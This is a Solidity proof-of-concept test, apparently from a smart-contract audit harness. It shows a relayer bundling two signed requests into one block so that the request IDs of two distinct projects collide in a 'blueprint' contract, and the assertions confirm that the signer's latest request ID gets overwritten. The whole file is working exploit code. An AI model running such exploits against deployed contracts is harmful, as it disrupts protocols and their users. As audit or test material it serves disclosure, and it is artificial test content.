// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_185_L12_r2 is ExhibitHarness {
    uint256 internal constant SIGNER_PK = 0xA11CE;
    address internal constant RELAYER = address(0xBADD);

    string internal RECPARAM = "eyJ0eXBlIjoiREEiLCJsYXRlbmN5Ijo1fQ==";
    string internal URL = "https://app.crestal.network";

    bytes32 internal pidA;
    bytes32 internal pidB;

    function signProposal(bytes32 pid) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestProposalDigest(pid, RECPARAM, URL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(SIGNER_PK, digest);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        address signer = vm.addr(SIGNER_PK);
        pidA = bytes32(uint256(0x1111));
        pidB = bytes32(uint256(0x2222));

        _victim(signer);
        _attacker(RELAYER);
        _protocol(address(blueprint));

        bytes memory sigA = signProposal(pidA);
        bytes memory sigB = signProposal(pidB);

        // Relayer bundles both signed requests into the same block (identical block.timestamp).
        // The requestID hash uses block.timestamp as salt and omits projectId, so two distinct
        // projects from the same signer with the same recParam collide.
        vm.startPrank(RELAYER);
        bytes32 ridA = blueprint.createProjectIDAndProposalRequestWithSig(pidA, RECPARAM, URL, sigA);
        bytes32 ridB = blueprint.createProjectIDAndProposalRequestWithSig(pidB, RECPARAM, URL, sigB);
        vm.stopPrank();

        // Harmful outcome: identical requestID issued twice in the same block.
        assertTrue(ridA == ridB, "requestIDs did not collide");

        // Both distinct projects now share the same requestProposalID and the signer's
        // latestProposalRequestID was silently overwritten: the backend cannot distinguish
        // the two requests.
        (, bytes32 reqA,) = blueprint.getProjectInfo(pidA);
        (, bytes32 reqB,) = blueprint.getProjectInfo(pidB);
        assertTrue(reqA == ridA && reqB == ridA, "projects do not share colliding requestID");
        assertTrue(blueprint.getLatestProposalRequestID(signer) == ridA, "latest requestID not overwritten");
    }
}
